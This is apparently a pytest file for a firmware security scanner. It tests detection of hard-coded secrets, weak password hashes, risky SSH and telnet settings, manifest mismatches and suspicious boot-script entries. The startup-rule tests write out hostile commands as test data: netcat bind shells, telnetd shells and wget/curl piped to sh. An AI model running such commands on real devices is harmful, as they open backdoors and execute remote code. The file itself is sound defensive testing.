"""FR-4 checks: secrets, accounts, SSH/inetd settings, startup scripts, manifest (Member B).
test_t1_* is T1 "planted secrets"; test_t2_* is T2 "suspicious startup entries" in the project's test list."""
import json

import pytest

import engine
from backend import engine_bridge
from engine import checks
from tests.engine_helpers import pairs, scan_files, scan_firmware
from testdata import build_testdata as td

CHECK_RULES = set(checks.ALL_RULES)


def only(result, rule_id):
    return [f for f in result["findings"] if f["rule_id"] == rule_id]


def check_findings(result):
    return [f for f in result["findings"] if f["rule_id"] in CHECK_RULES]


def check_suppressed(result):
    return [s for s in result["suppressed"] if s["rule_id"] in CHECK_RULES]


def evidence(result, rule_id):
    return [f["evidence"] for f in only(result, rule_id)]


# ----------------------------------------------------------------------------- T1: planted secrets

def test_t1_every_planted_secret_is_found_on_the_right_line(tmp_path):
    result = scan_firmware(tmp_path, "secrets_camera")
    assert pairs(result["findings"]) == {
        ("SEC-002", "etc/camera.conf", 3), ("SEC-002", "etc/camera.conf", 4),
        ("CRED-001", "etc/shadow", 1), ("CRED-002", "etc/shadow", 2),
        ("CFG-001", "etc/ssh/sshd_config", 1), ("CFG-002", "etc/ssh/sshd_config", 2),
        ("SEC-001", "etc/ssl/device.key", 1), ("SEC-003", "usr/bin/uploader", None)}
    assert result["suppressed"] == []


def test_t1_evidence_is_masked_in_the_agreed_format(tmp_path):
    result = scan_firmware(tmp_path, "secrets_camera")
    assert evidence(result, "SEC-002") == ["admin_password=Su****** (16 chars)", "api_key=fl****** (24 chars)"]
    assert evidence(result, "CRED-001") == ["root:<empty>"]
    assert evidence(result, "CRED-002") == ["support:$1$******"]
    assert evidence(result, "SEC-001") == ["-----BEGIN RSA PRIVATE KEY-----"]
    assert evidence(result, "SEC-003") == ["AKIA************1234"]
    assert evidence(result, "CFG-001") == ["PermitRootLogin yes"]
    assert evidence(result, "CFG-002") == ["PermitEmptyPasswords yes"]


def test_t1_no_full_secret_appears_anywhere_in_the_result(tmp_path):
    text = json.dumps(scan_firmware(tmp_path, "secrets_camera"))
    for secret in ("Summer2024Camera", "fl_test_FAKE000000000000", "FAKETESTKEY0", "FAKE-KEY-FOR-TESTING",
                   td._fake_hash("support", 22)):
        assert secret not in text


def test_t1_severity_reason_and_recommendation_come_from_the_rule(tmp_path):
    result = scan_firmware(tmp_path, "secrets_camera")
    severity = {f["rule_id"]: f["severity"] for f in result["findings"]}
    assert severity == {"SEC-002": "high", "CRED-001": "critical", "CRED-002": "high", "CFG-001": "medium",
                        "CFG-002": "high", "SEC-001": "critical", "SEC-003": "high"}
    assert all(f["reason"] and f["recommendation"] for f in result["findings"])
    assert only(result, "CRED-002")[0]["reason"] == "Account 'support' uses an MD5 password hash."
    assert only(result, "SEC-002")[0]["reason"] == "'admin_password' is assigned a literal value in the image."


@pytest.mark.parametrize("name", ["clean_router", "packed_sensor"])
def test_t1_clean_and_packed_folders_have_no_check_findings(tmp_path, name):
    result = scan_firmware(tmp_path, name)
    assert check_findings(result) == [] and check_suppressed(result) == []


def test_every_look_alike_in_false_positives_is_set_aside_by_the_checks(tmp_path):
    result = scan_firmware(tmp_path, "false_positives")
    assert result["findings"] == []
    assert {(s["rule_id"], s["path"], s["line"], s["reason"]) for s in check_suppressed(result)} == {
        ("SEC-002", "etc/app.conf", 1, "the line is a comment"),
        ("SEC-002", "etc/app.conf", 2, "'password' is set to a placeholder, not a real value"),
        ("SEC-002", "etc/app.conf", 3, "'token' is set to a placeholder, not a real value"),
        ("SEC-002", "etc/app.conf", 4, "'api_key' is set to a placeholder, not a real value"),
        ("START-001", "etc/init.d/rcS", 3, "the line is commented out, so it does not run"),
        ("SEC-003", "usr/share/README", 2, "the key is a published documentation example")}


def test_rules_in_disabled_rules_do_not_run_and_leave_no_trace(tmp_path):
    result = scan_firmware(tmp_path, "secrets_camera", disabled_rules=sorted(CHECK_RULES))
    assert result["findings"] == [] and result["suppressed"] == []
    one = scan_firmware(tmp_path / "b", "secrets_camera", disabled_rules=["SEC-002"])
    assert "SEC-002" not in {f["rule_id"] for f in one["findings"]} and len(one["findings"]) == 6


# ----------------------------------------------------------------------------- SEC-002 edge cases

@pytest.mark.parametrize("line, shown", [
    ("password=hunter22", "password=hu****** (8 chars)"),
    ('password = "my long pass"', "password=my****** (12 chars)"),
    ("db_passwd: 'abcdef'", "db_passwd=ab****** (6 chars)"),
    ('"api-key": "k3y-value-1"', "api-key=k3****** (11 chars)"),
    ("--password=abcd", "password=ab****** (4 chars)"),
    ("AUTH_TOKEN=abc123", "AUTH_TOKEN=ab****** (6 chars)"),
    ("secret_key=zzzzzz1", "secret_key=zz****** (7 chars)"),
])
def test_hard_coded_secrets_are_flagged_and_masked(tmp_path, line, shown):
    result = scan_files(tmp_path, {"etc/app.conf": line + "\n"})
    assert evidence(result, "SEC-002") == [shown]


def test_a_very_short_secret_is_never_shown_in_full(tmp_path):
    result = scan_files(tmp_path, {"etc/app.conf": "password=ab\n"})
    assert evidence(result, "SEC-002") == ["password=a****** (2 chars)"]


@pytest.mark.parametrize("value", ["CHANGE_ME", "changeme", "<your-token-here>", "YOUR_API_KEY", "${PASSWORD}",
                                   "$PASS", "%s", "true", "none", "xxxxxxxx", "********", "replace-me"])
def test_placeholders_are_set_aside_not_flagged(tmp_path, value):
    result = scan_files(tmp_path, {"etc/app.conf": f"password={value}\n"})
    assert result["findings"] == []
    assert [s["reason"] for s in result["suppressed"]] == ["'password' is set to a placeholder, not a real value"]


@pytest.mark.parametrize("line", ["password_file=/etc/pw", "max_token_length=5", "password=", "echo password", "tokenizer=x1"])
def test_lines_that_are_not_assignments_of_a_secret_are_ignored_silently(tmp_path, line):
    result = scan_files(tmp_path, {"etc/app.conf": line + "\n"})
    assert result["findings"] == [] and result["suppressed"] == []


def test_a_secret_in_a_text_file_outside_config_folders_is_still_found(tmp_path):
    assert evidence(scan_files(tmp_path, {"www/notes.txt": "password=hunter22\n"}), "SEC-002") == [
        "password=hu****** (8 chars)"]


# ----------------------------------------------------------------------------- SEC-001 / SEC-003

@pytest.mark.parametrize("header", ["RSA PRIVATE KEY", "EC PRIVATE KEY", "OPENSSH PRIVATE KEY", "PRIVATE KEY",
                                    "ENCRYPTED PRIVATE KEY"])
def test_private_key_headers_are_found(tmp_path, header):
    pem = "-----BEGIN " + header + "-----\nQUJD\n-----END " + header + "-----\n"
    result = scan_files(tmp_path, {"etc/key.pem": pem})
    assert evidence(result, "SEC-001") == ["-----BEGIN " + header + "-----"]


def test_public_keys_and_certificates_are_not_private_keys(tmp_path):
    pem = "-----BEGIN " + "PUBLIC KEY-----\nQUJD\n-----BEGIN CERTIFICATE-----\nQUJD\n"
    assert only(scan_files(tmp_path, {"etc/key.pem": pem}), "SEC-001") == []


def test_a_private_key_inside_a_program_is_found(tmp_path):
    program = b"\x7fELF\x02\x01\x01" + bytes(9) + b"\x00-----BEGIN " + b"EC PRIVATE KEY-----\x00" + b"main\x00" * 300
    result = scan_files(tmp_path, {"usr/bin/tool": program})
    assert [(f["rule_id"], f["line"]) for f in only(result, "SEC-001")] == [("SEC-001", None)]


@pytest.mark.parametrize("key, shown", [("AKIAABCDEFGHIJKLMNOP", "AKIA************MNOP"),
                                        ("ASIAABCDEFGHIJKLMNOP", "ASIA************MNOP")])
def test_cloud_key_ids_are_found_and_masked(tmp_path, key, shown):
    assert evidence(scan_files(tmp_path, {"etc/cloud.conf": f"id={key}\n"}), "SEC-003") == [shown]


@pytest.mark.parametrize("text", ["AKIAABCDEFGHIJKLMNO", "AKIAABCDEFGHIJKLMNOPQ", "xAKIAABCDEFGHIJKLMNOP", "akiaabcdefghijklmnop"])
def test_things_that_are_not_cloud_keys_are_ignored(tmp_path, text):
    assert only(scan_files(tmp_path, {"etc/cloud.conf": text + "\n"}), "SEC-003") == []


def test_a_cloud_key_in_a_comment_is_still_flagged(tmp_path):
    """A real key left in a comment is still leaked, so comments do not hide SEC-003."""
    assert len(only(scan_files(tmp_path, {"etc/cloud.conf": "# id=AKIAABCDEFGHIJKLMNOP\n"}), "SEC-003")) == 1


# ----------------------------------------------------------------------------- CRED-001 / CRED-002

def test_account_hashes_and_empty_passwords(tmp_path):
    shadow = ("a::1:0:::::\n"                       # empty
              "b:$1$salt$abcdefghij:1:::::\n"        # MD5 crypt
              "c:$apr1$salt$abcdefghij:1:::::\n"     # Apache MD5
              "d:ab1234567890x:1:::::\n"             # 13 characters: classic DES
              "e:$6$salt$abcdefghij:1:::::\n"        # SHA-512: fine
              "f:*:1:::::\n" "g:!:1:::::\n" "h:!!:1:::::\n" "i:x:1:::::\n"      # locked or in shadow
              "# j::1\n")
    result = scan_files(tmp_path, {"etc/shadow": shadow})
    assert [(f["rule_id"], f["line"], f["evidence"]) for f in check_findings(result)] == [
        ("CRED-001", 1, "a:<empty>"), ("CRED-002", 2, "b:$1$******"),
        ("CRED-002", 3, "c:$apr1$******"), ("CRED-002", 4, "d:ab******")]
    assert only(result, "CRED-002")[2]["reason"] == "Account 'd' uses a DES password hash."


def test_an_empty_password_in_passwd_is_found_too(tmp_path):
    assert evidence(scan_files(tmp_path, {"etc/passwd": "root::0:0:root:/root:/bin/sh\n"}), "CRED-001") == ["root:<empty>"]


# ----------------------------------------------------------------------------- CFG rules

@pytest.mark.parametrize("text, rule", [
    ("PermitRootLogin yes", "CFG-001"), ("permitrootlogin YES", "CFG-001"), ("PermitRootLogin=yes", "CFG-001"),
    ('PermitRootLogin "yes"', "CFG-001"), ("PermitEmptyPasswords yes", "CFG-002"),
])
def test_dangerous_ssh_settings_are_flagged(tmp_path, text, rule):
    assert [f["rule_id"] for f in check_findings(scan_files(tmp_path, {"etc/ssh/sshd_config": text + "\n"}))] == [rule]


@pytest.mark.parametrize("text", ["PermitRootLogin no", "PermitRootLogin prohibit-password",
                                  "PermitEmptyPasswords no", "PermitRootLogin"])
def test_safe_ssh_settings_are_not_flagged(tmp_path, text):
    result = scan_files(tmp_path, {"etc/ssh/sshd_config": text + "\n"})
    assert result["findings"] == [] and result["suppressed"] == []


def test_a_commented_out_ssh_setting_is_set_aside(tmp_path):
    result = scan_files(tmp_path, {"etc/ssh/sshd_config": "#PermitRootLogin yes\n"})
    assert result["findings"] == []
    assert [(s["rule_id"], s["reason"]) for s in result["suppressed"]] == [("CFG-001", "the line is a comment")]


def test_ssh_setting_names_are_only_read_in_sshd_config(tmp_path):
    assert scan_files(tmp_path, {"etc/other.conf": "PermitRootLogin yes\n"})["findings"] == []


def test_telnet_in_inetd_conf_is_flagged_and_other_services_are_not(tmp_path):
    inetd = "ftp stream tcp nowait root /usr/sbin/ftpd ftpd\ntelnet stream tcp nowait root /usr/sbin/telnetd telnetd\n"
    assert [(f["rule_id"], f["line"]) for f in check_findings(scan_files(tmp_path, {"etc/inetd.conf": inetd}))] == [("CFG-003", 2)]


def test_a_commented_out_telnet_line_in_inetd_conf_is_set_aside(tmp_path):
    result = scan_files(tmp_path, {"etc/inetd.conf": "#telnet stream tcp nowait root /usr/sbin/telnetd telnetd\n"})
    assert result["findings"] == [] and [s["reason"] for s in result["suppressed"]] == ["the line is a comment"]


# ----------------------------------------------------------------------------- T2: suspicious startup entries

def test_t2_every_suspicious_startup_entry_is_found(tmp_path):
    result = scan_firmware(tmp_path, "startup_gateway")
    assert pairs(result["findings"]) == {
        ("MAN-001", "etc/init.d/rcS", None), ("CFG-003", "etc/inetd.conf", 1),
        ("START-001", "etc/init.d/S99monitor", 2), ("START-001", "etc/init.d/rcS", 4),
        ("START-002", "etc/init.d/rcS", 5), ("START-003", "etc/init.d/rcS", 6),
        ("STR-002", "etc/init.d/rcS", 5)}
    assert [(s["rule_id"], s["line"]) for s in result["suppressed"]] == [("STR-001", 5)]


def test_t2_evidence_and_wording(tmp_path):
    result = scan_firmware(tmp_path, "startup_gateway")
    assert evidence(result, "START-001") == ["nc -l -p 4444 -e /bin/sh &", "telnetd -l /bin/sh -p 2323 &"]
    assert evidence(result, "START-002") == ["wget http://203.0.113.50/update.sh -O - | sh"]
    assert evidence(result, "START-003") == ["/tmp/agent &"]
    assert evidence(result, "CFG-003") == ["telnet stream tcp nowait root /usr/sbin/telnetd telnetd"]
    assert only(result, "START-002")[0]["severity"] == "critical"
    assert only(result, "START-002")[0]["reason"] == "The script downloads a file and runs it at boot."


def test_t2_changed_file_is_reported_with_both_hashes(tmp_path):
    (finding,) = only(scan_firmware(tmp_path, "startup_gateway"), "MAN-001")
    declared, actual = td.sha256(td.CLEAN_RCS), td.sha256(td.startup_gateway()["etc/init.d/rcS"])
    assert finding["path"] == "etc/init.d/rcS" and finding["line"] is None and finding["severity"] == "high"
    assert finding["evidence"] == f"declared {declared[:16]}... actual {actual[:16]}..."


@pytest.mark.parametrize("line, rule", [
    ("telnetd -l /bin/sh", "START-001"),
    ("/usr/sbin/telnetd &", "START-001"),
    ("busybox telnetd -p 23", "START-001"),
    ("exec /usr/sbin/in.telnetd", "START-001"),
    ("[ -x /usr/sbin/telnetd ] && /usr/sbin/telnetd &", "START-001"),
    ("nc -lp 4444 -e /bin/sh &", "START-001"),
    ("ncat --listen 4444 --exec /bin/sh", "START-001"),
    ("curl http://x.net/a | sh", "START-002"),
    ("wget -q -O - http://x.net/a | /bin/sh", "START-002"),
    ("sh /tmp/boot.sh", "START-003"),
    ("nohup /var/tmp/agent &", "START-003"),
    ("cd /x; /dev/shm/run", "START-003"),
])
def test_dangerous_startup_lines_are_flagged(tmp_path, line, rule):
    result = scan_files(tmp_path, {"etc/init.d/rcS": f"#!/bin/sh\n{line}\n"})
    assert rule in {f["rule_id"] for f in only_startup(result)}


def only_startup(result):
    return [f for f in result["findings"] if f["rule_id"].startswith("START")]


@pytest.mark.parametrize("line", [
    "/sbin/httpd &", "mount -a", "echo starting telnetd soon", "[ -x /usr/sbin/telnetd ] && echo yes",
    "nc -l -p 4444 > /tmp/log", "nc 10.0.0.1 80", "chmod +x /tmp/agent", "cd /tmp", "mkdir -p /tmp/run",
    "echo hi > /tmp/log", "wget http://x.net/a -O /tmp/a", "curl http://x.net/a > /tmp/a",
])
def test_ordinary_startup_lines_are_not_flagged(tmp_path, line):
    assert only_startup(scan_files(tmp_path, {"etc/init.d/rcS": f"#!/bin/sh\n{line}\n"})) == []


def test_download_then_run_on_a_later_line_is_flagged_at_the_download(tmp_path):
    script = "#!/bin/sh\nwget http://x.net/a -O /tmp/a\nchmod +x /tmp/a\n/tmp/a &\n"
    result = scan_files(tmp_path, {"etc/init.d/rcS": script})
    assert [(f["rule_id"], f["line"]) for f in only_startup(result)] == [("START-002", 2), ("START-003", 4)]


def test_download_and_run_on_the_same_line_is_flagged(tmp_path):
    result = scan_files(tmp_path, {"etc/init.d/rcS": "wget http://x.net/a -O /opt/a && sh /opt/a\n"})
    assert [(f["rule_id"], f["line"]) for f in only_startup(result)] == [("START-002", 1)]


def test_commented_out_startup_lines_are_set_aside_for_each_rule(tmp_path):
    script = "#!/bin/sh\n# telnetd -p 23 &\n#curl http://x.net/a | sh\n# /tmp/agent &\n"
    result = scan_files(tmp_path, {"etc/init.d/rcS": script})
    assert only_startup(result) == []
    assert [(s["rule_id"], s["line"], s["reason"]) for s in check_suppressed(result)] == [
        ("START-001", 2, "the line is commented out, so it does not run"),
        ("START-002", 3, "the line is commented out, so it does not run"),
        ("START-003", 4, "the line is commented out, so it does not run")]


def test_startup_rules_apply_to_startup_files_only(tmp_path):
    assert only_startup(scan_files(tmp_path, {"www/help.sh": "#!/bin/sh\ntelnetd &\n"})) == []


# ----------------------------------------------------------------------------- MAN-001 / MAN-002

def manifest_for(files, **override):
    declared = {path: td.sha256(data) for path, data in files.items()}
    declared.update(override)
    return json.dumps({"name": "x", "vendor": "y", "version": "1", "files": declared})


def test_a_file_missing_from_the_manifest_is_flagged(tmp_path):
    files = {"etc/a.conf": b"x=1\n", "etc/b.conf": b"y=2\n"}
    result = scan_files(tmp_path, {**files, "etc/extra.conf": b"z=3\n", "manifest.json": manifest_for(files)})
    assert [(f["rule_id"], f["path"], f["line"], f["evidence"]) for f in check_findings(result)] == [
        ("MAN-002", "etc/extra.conf", None, "not listed in manifest.json")]
    assert only(result, "MAN-002")[0]["severity"] == "low"


def test_matching_hashes_give_no_manifest_findings_and_case_does_not_matter(tmp_path):
    files = {"etc/a.conf": b"x=1\n"}
    upper = {"etc/a.conf": td.sha256(files["etc/a.conf"]).upper()}
    result = scan_files(tmp_path, {**files, "manifest.json": manifest_for(files, **upper)})
    assert check_findings(result) == []


def test_without_a_manifest_the_manifest_rules_are_skipped(tmp_path):
    result = scan_files(tmp_path, {"etc/a.conf": "x=1\n"})
    assert check_findings(result) == []
    assert "no manifest hashes to compare" in result["stages"][1]["detail"]


def test_a_manifest_that_declares_no_files_does_not_flag_everything(tmp_path):
    result = scan_files(tmp_path, {"etc/a.conf": "x=1\n", "manifest.json": json.dumps({"name": "x", "files": {}})})
    assert check_findings(result) == []


def test_manifest_rules_can_be_switched_off(tmp_path):
    result = scan_firmware(tmp_path, "startup_gateway", disabled_rules=["MAN-001"])
    assert only(result, "MAN-001") == []


# ----------------------------------------------------------------------------- robustness and contract

def test_check_findings_for_a_missing_file_are_not_fatal(tmp_path):
    entry = {"path": "etc/gone.conf", "size": 10, "sha256": "0" * 64, "type": "text", "category": "config", "entropy": 3.0}
    (tmp_path / "snapshot").mkdir()
    from backend import settings
    result = engine.analyse(tmp_path / "snapshot", dict(settings.DEFAULT_CONFIG), [entry], {})
    assert result["findings"] == [] and "1 files could not be read" in result["stages"][1]["detail"]


@pytest.mark.parametrize("name", list(td.BUILDERS))
def test_checks_stage_reports_its_work_and_the_backend_accepts_the_result(tmp_path, name):
    result = scan_firmware(tmp_path, name)
    stage = result["stages"][1]
    assert stage["key"] == "checks" and stage["status"] == "passed" and stage["ms"] >= 0
    assert stage["detail"].startswith(f"{len(check_findings(result))} issues, {len(check_suppressed(result))} suppressed")
    engine_bridge.normalise(result, engine)


def test_the_real_engine_finds_the_planted_secrets_inside_the_real_backend(server, analyst):
    from tests.conftest import make_zip
    server.app.state.engine = engine
    scan = analyst.upload(make_zip(td.secrets_camera()), name="secrets_camera.zip").json()["scan"]
    assert scan["status"] == "completed" and scan["finding_count"] == 8
    result = analyst.get(f"/api/scans/{scan['id']}").json()["scan"]["result"]
    assert {f["rule_id"] for f in result["findings"]} == {"SEC-001", "SEC-002", "SEC-003", "CRED-001",
                                                          "CRED-002", "CFG-001", "CFG-002"}
    assert "Summer2024Camera" not in json.dumps(result)